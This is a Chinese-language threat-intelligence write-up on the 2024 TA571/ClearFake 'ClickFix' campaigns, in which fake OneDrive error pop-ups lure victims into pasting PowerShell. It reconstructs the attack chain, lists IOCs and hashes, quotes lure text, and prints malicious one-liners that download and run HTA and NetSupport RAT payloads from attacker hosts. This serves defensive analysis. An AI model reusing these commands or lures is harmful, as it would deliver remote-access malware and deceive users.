# [事件] 伪造OneDrive云盘连接报错0x8004de86弹窗诱导复制脚本至PowerShell执行

* **攻击类型**：ClickFix 命令诱导（Pastejacking / 剪贴板劫持）与仿冒微软 OneDrive / Word Online 业务文档报错 HTML 钓鱼附件投递
* **活跃时间与地区**：2024 年 3 月至 2024 年 7 月（Proofpoint 最早于 2024 年 3 月 1 日捕获 TA571 行动，4 月初起观测 ClearFake/ClickFix 集群，5 月 27–28 日及 6–7 月持续演变） · 全球企业终端 · Proofpoint 观测显示 TA571 单波邮件投递规模达 **10 万封以上（over 100,000 messages）**，波及全球**数千家企业组织**；Trellix 统计其捕获了 **150 个不同哈希** 的钓鱼 `.html` 附件样本。
* **涉事软件与样本**：
  * **仿冒界面与诱饵载体**：Microsoft OneDrive 共享文档预览页（显示文件 `"Reports.pdf"` 与真实错误码 `"Error 0x8004de86"`）、Microsoft Word 预览页（提示未安装 `"Word Online"` 扩展）、浏览器根证书/更新故障提示页；邮件附件命名如 `clarify_27-May_202017.html`、`clarify_27-May_690357.html`、`clarify_15-june_586190.html`（通过随机填充内容生成半唯一哈希）
  * **最终恶意家族**：DarkGate、NetSupport RAT（`client32.exe`）、Matanbuchus（`Inkpad3.dll` / `Inkpad_honeymoon.msp`）、Lumma Stealer（经 DOILoader/IDAT Loader/HijackLoader 加载，并衍生 `am.exe` Amadey、`ma.exe` XMRig、`cl.exe` 剪贴板劫持器与 JaskaGO）、Vidar Stealer
  * **载荷投递域与 C2 基础设施**：
    * Trellix / TA571 OneDrive 波次：`hxxps://kostumn1[.]ilabserver[.]com`（下载 `1.zip` 及 2 字符命名 ZIP 如 `st.zip`、`D7.zip`、`wi.zip`、`C9.zip`、`DJ.zip`、`Ap.zip`、`hf.zip`），DarkGate C2 `91.222.173[.]113`
    * TA571 2024 年 5 月波次：`hxxps://cdn3535[.]shop/1[.]zip`（NetSupport RAT）、`hxxps://lashakhazhalia86dancer[.]com/c[.]txt`（DarkGate HTA）、`hxxp://languangjob[.]com/pandstvx`（DarkGate）、`hxxp://mylittlecabbage[.]net/qhsddxna` 与 `xcdttafq`（DarkGate C2）、`hxxps://jenniferwelsh[.]com/header.png`（伪装为图片的 HTA 载荷）；发件回复邮箱 `rechtsanwalt@ra-silberkuhl[.]com`
    * ClearFake / ClickFix（`pley[.]es` iframe）：币安智能链合约（EtherHiding）→ Keitaro TDS → `hxxps://rtattack[.]baqebei1[.]online/df/tt`、`hxxps://oazevents[.]com/loader[.]html`
  * **关键样本哈希**：
    * HTML 附件示例（SHA-256，Proofpoint）：`11909c0262563f29d28312baffb7ff027f113512c5a76bab7c5870f348ff778f`（2024-03-01）、`07e0c15adc6fcf6096dd5b0b03c20145171c00afe14100468f18f01876457c80`（2024-05-27 OneDrive 变体）、`9701fec71e5bbec912f69c8ed63ffb6dba21b9cca7e67da5d60a72139c1795d1`（2024-05-28）
    * Trellix 公布的部分 `.html` 附件样本（MD5）：`d6faa6bd1732517f260d94feb3cdbfc2`、`1152103edc64ddee7ea4e07cd5dd78ae`、`ef082ddcbf5c94f1da1d2026d36b6b3f`、`55cf60a640fc773a7c38de9c5e44da30`、`cf16271bfe826db5ef0c1a67433a619f` 等共 20 例
    * 载荷组件（MD5，Trellix）：`AutoIt3.exe` `c56b5f0201a3b3de53e561fe76912bfd`；`script.a3x` 7 例（如 `beb8a50f67424c3b70cb56fc8833d246`、`04cdff477585cb0747ecd20052f03c2e`、`404bd47f17d482e139e64d0106b8888d` 等）；2 字符 `.zip` 7 例（如 `763d557c3e4c57f7d6132a444a930386`、`d0ad617ed1812822eebc9592d49a575c` 等）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（大批量业务钓鱼邮件投递伪造文档 HTML 附件）

* **行为序列与强迫交互**：
  1. **垃圾邮件大批量投递 `.html` 附件**：初始访问代理（IAB）团伙 **TA571** 向全球数千家企业的员工发送海量钓鱼邮件（单波超 10 万封），邮件不直接附带 `.exe`/`.zip` 可执行文件或恶意链接以绕过邮件安全网关，而是携带诸如 `clarify_27-May_202017.html`、`clarify_15-june_586190.html` 的本地 HTML 附件。攻击者还在 HTML 源码中填充随机噪声内容，制造出上百个互不相同的哈希值以规避基于文件签名的静态拦截。
  2. **并行网页注入通道（ClearFake / `pley[.]es` ClickFix）**：在平行活动中，ClearFake 与 ClickFix 集群通过入侵合法网站植入恶意 HTML/JavaScript 或 `pley[.]es` iframe（ClearFake 利用币安智能链智能合约隐藏脚本，即 EtherHiding，并经 Keitaro TDS 过滤），向网站访客弹出高度相似的报错浮层。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 邮件附件以业务澄清或共享报表（如 `clarify_*.html`、`"Reports.pdf"`）为名，诱导收件人双击在本地默认浏览器中打开该 HTML 文档。

#### 阶段 2：仿真 OneDrive 报错 `0x8004de86` 弹窗与真伪混合增信

* **行为序列与强迫交互**：
  1. **高仿微软 OneDrive 文档背景与真实错误码**：受害者在浏览器打开 `.html` 附件后，页面渲染出仿冒 Microsoft OneDrive 界面，背景展示一个名为 `"Reports.pdf"` 的待阅文档，前景弹出名为 `"Error 0x8004de86"` 的错误对话框（`0x8004de80`/`0x8004de86` 在微软官方体系中确为真实的 OneDrive 登录同步错误代码，极具迷惑性）。
  2. **双按钮真伪混淆设计**：弹窗下方并排提供两个按钮——`"Details"` 与 `"How to fix"`：
     * 点击 **`"Details"`**：浏览器直接跳转到**真实合法的微软官方支持页面**（`learn.microsoft.com` 关于 `Troubleshooting DNS` 的排障文档），利用微软官方域名背书彻底打消受害者的怀疑；
     * 点击 **`"How to fix"`**：触发页面内嵌 JavaScript 的 `GD` 函数，利用 `atob()` 将隐藏在 `title` 属性等元素中的 Base64 字符串解码，并调用 `document.execCommand` 将恶意 PowerShell 命令静默写入系统剪贴板。
  3. **同类变体话术演变（TA571 2024 年 3–5 月演进）**：
     * **2024 年 3 月 Word Online 变体**：页面仿冒 Microsoft Word 报错称未安装 `"Word Online"` 扩展，提供 `"How to fix"`（写入剪贴板 PowerShell）与 `"Auto-fix"`（调用 `search-ms:` 协议在 Windows 资源管理器展示 WebDAV 托管的 `fix.msi`/`fix.vbs`）；
     * **2024 年 5 月 28 日根证书变体**：TA571 借鉴 ClearFake 话术，将错误提示改为要求点击 `"Fix"` 按钮以安装 `"root certificate"`（根证书），同时刻意删去页面上关于“复制/粘贴”的字面提示以降低警觉；
     * **ClickFix (`pley[.]es`) 变体**：弹窗伪装为浏览器更新故障，直接引导受害者打开拥有管理员权限的 `"Windows PowerShell (Admin)"`（触发 UAC 提权弹窗）。
* **真实诱骗原话 / 界面文案**：

> **【仿冒 OneDrive 弹窗界面文案】**
> * `"Error 0x8004de86"`（错误窗口标题）
> * `"Failed to connect to the 'OneDrive' cloud service. To fix the error, you need to update the DNS cache manually."`（直译：“连接‘OneDrive’云服务失败。要修复此错误，您需要手动更新 DNS 缓存。”）
> * `"Details"` / `"How to fix"`（弹窗双按钮标签）
>
> **【同类 TA571 变体弹窗文案】**
> * `"'Word Online' extension is not installed"`（直译：“未安装‘Word Online’扩展程序”）——按钮为 `"How to fix"` 与 `"Auto-fix"`
> * `"install the root certificate"`（直译：“安装根证书”）——ClearFake 及 TA571 5 月 28 日 `"Fix"` 按钮话术
> * `"Windows PowerShell (Admin)"`（ClickFix `pley[.]es` iframe 中要求用户以管理员权限打开的终端名称）

#### 阶段 3：端内强迫交互（诱导 `Win + X` 启动 PowerShell 或 `Win + R` 粘贴执行）

* **行为序列与强迫交互**：
  1. **动态切换指引视图**：受害者点击 `"How to fix"` 后，原报错框即时切换为图文分步操作指南。
  2. **两条交互执行路径**：
     * **路径 A（Trellix OneDrive 案例及 TA571 早期）：`Win + X` 快速链接菜单 → PowerShell 右键粘贴**。页面指引员工按下 `Windows Key + X` 打开快速访问菜单，点击启动 Windows PowerShell，并在控制台窗口内**右键单击（Right-click）**。由于 PowerShell 控制台默认支持右键即粘贴且末尾自带换行符，员工甚至来不及看清命令内容便直接触发执行。
     * **路径 B（TA571 5 月 28 日等）：`Win + R` 运行对话框四步盲贴**。仅需“点击网页按钮 → `Win + R` 打开运行框 → `Ctrl + V` 粘贴 → `Enter` 回车”四步即可完成；为消除疑虑，恶意命令通常先执行无害的 `ipconfig /flushdns` 并弹出伪装成功提示。
* **真实诱骗原话 / 界面文案**：

> **【PowerShell 执行后回显的伪装完成提示】**
> * `"The operation completed successfully, please reload the page."`（直译：“操作已成功完成，请重新加载页面。”——由剪贴板 PowerShell 命令在终端输出，诱骗员工以为 DNS 缓存已刷新成功）
>
> **【原文转述话术】**
> * 点击 `"How to fix"` 按钮后，页面切换为具体步骤说明，指示用户按下 `Windows 键 + X` 打开快速链接菜单，启动 Windows PowerShell 终端，将内容粘贴到控制台并按回车执行；在 5 月 28 日变体中则指示用户打开 `Win+R`「运行」对话框粘贴执行。

#### 阶段 4：DNS 刷新障眼法、AutoIt3 释放与 DarkGate / NetSupport 远控植入

* **行为序列与强迫交互**：
  1. **Trellix OneDrive / AutoIt 投递链**：
     * 剪贴板中经过 Base64 解码的 PowerShell 首先真实执行 `ipconfig /flushdns` 掩人耳目；
     * 随后在系统盘根目录创建 `C:\downloads` 文件夹，向 `hxxps://kostumn1[.]ilabserver[.]com` 下载一个双字符命名的压缩包（如 `st.zip`、`D7.zip`、`wi.zip` 等）并重命名解压，释放核心载荷 `script.a3x` 与合法解释器副本 `AutoIt3.exe`；
     * 调用 `AutoIt3.exe script.a3x` 激活 DarkGate 远控木马（关联 C2 `91.222.173[.]113`），最后在终端打印 `"The operation completed successfully, please reload the page."` 稳住受害者。
  2. **TA571 5 月多分支载荷与自清理链（Proofpoint 实证）**：
     * **DarkGate HTA 分支**：执行 `cmd /c start /min powershell invoke-webrequest -uri hxxps://lashakhazhalia86dancer[.]com/c.txt -outfile c:\users\public\default.hta; start-process c:\users\public\default.hta;`（或伪装拉取 `jenniferwelsh[.]com/header.png` 存为 `c:\users\public\or.hta`），并立即调用 `Set-Clipboard -Value ' ';exit;` 清空剪贴板消除痕迹；
     * **NetSupport RAT 分支**：执行 `cmd /c start /min powershell` 下载 `cdn3535[.]shop/1[.]zip` 至 `c:\users\public\start.zip`，解压后直接启动 `c:\users\public\client\client32.exe` 建立远控并清空剪贴板；
     * **Matanbuchus 分支**：Word Online 变体通过 MSI 调用 `msiexec -z` 触发 `Inkpad3.dll` 的 `DllUnregisterServer` 导出函数释放 `Inkpad_honeymoon.msp` 安装 Matanbuchus 后门。
  3. **ClearFake 五重恶意家族级联链（Proofpoint）**：
     * 若落入 ClearFake 分支，四层嵌套 PowerShell 会通过 WMI 查询系统温度以逃避沙箱（无温度返回则退出），解密 AES 脚本下载 `data.zip`，利用合法签名程序侧加载 DLL 激活 DOILoader/IDAT Loader/HijackLoader，加载 **Lumma Stealer**，并进一步并发拉取 `am.exe`（**Amadey** → **JaskaGO**）、`ma.exe`（**XMRig** 门罗币挖矿）与 `cl.exe`（剪贴板加密货币地址替换劫持器）。

---

### 真实样本静态逆向与代码对抗特征

* **HTML 附件内嵌 JS 剪贴板写入机制（Trellix `GD` 函数）**：
  * 点击 `"How to fix"` 后调用内置脚本的 `GD` 函数，使用 `atob()` 对隐藏在 HTML 属性（如 `title`）中的双层/单层 Base64 字符串解码，再经由 `execCommand` 写入系统剪贴板；Proofpoint 同时观测到攻击者还采用双重 Base64、反转 Base64 或隐藏 DOM 元素等变体存放命令。
* **TA571 剪贴板实际落地 PowerShell 命令（Proofpoint IOC 实证）**：
  * **DarkGate HTA 投递与剪贴板擦除**：
    ```powershell
    cmd /c start /min powershell invoke-webrequest -uri hxxps://lashakhazhalia86dancer[.]com/c.txt -outfile c:\users\public\default.hta; start-process c:\users\public\default.hta;
    cmd /c start /min powershell $Id = 'c:\users\public\or.hta';invoke-webrequest -uri hxxps://jenniferwelsh[.]com/header.png -outfile $Id;start-process $Id;Set-Clipboard -Value ' ';exit;
    ```
  * **NetSupport RAT 投递与剪贴板擦除**：
    ```powershell
    cmd /c start /min powershell $st='c:\users\public';$om=$st+'\start.zip';$ps=$st+'\client\client32.exe';invoke-webrequest -uri hxxps://cdn3535[.]shop/1.zip -outfile $om;expand-archive $om $st; start-process $ps;Set-Clipboard -Value ' ';exit;
    ```
* **HTML 随机噪声填充抗哈希查杀**：
  TA571 在多数邮件活动中有意在 `.html` 附件尾部或注释区填充随机内容，使得同一波投递产生超过 150 个不同的 MD5/SHA-256 哈希，绕过邮件网关的静态哈希阻断。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Trellix: OneDrive Pastejacking Phishing and Downloader Campaign](https://www.trellix.com/blogs/research/onedrive-pastejacking)
  * [Proofpoint: From Clipboard to Compromise PowerShell Self-Pwn](https://www.proofpoint.com/us/blog/threat-insight/clipboard-compromise-powershell-self-pwn)
